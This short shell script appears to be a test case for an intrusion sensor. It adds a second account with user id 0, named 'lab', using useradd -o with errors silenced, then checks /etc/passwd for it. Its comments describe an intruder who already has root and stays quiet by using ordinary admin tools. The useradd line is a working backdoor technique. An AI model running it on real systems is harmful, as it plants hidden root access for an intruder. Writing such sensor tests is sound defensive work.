#!/bin/sh
# @file useradd-second-root.sh
# @brief A second account with user id 0 is added with useradd -o, the tool of the system for it.
# @author Santiago Caicedo
#
# source: an intruder who is root and uses the tools as an administrator would: the sensor does not read what the file says
# needs: useradd grep
# expect: none
# quiet: as-the-tools

useradd -o -u 0 -g 0 -M -d /root -s /bin/sh lab 2>/dev/null
grep -q "^lab:x:0:0:" /etc/passwd && echo changed
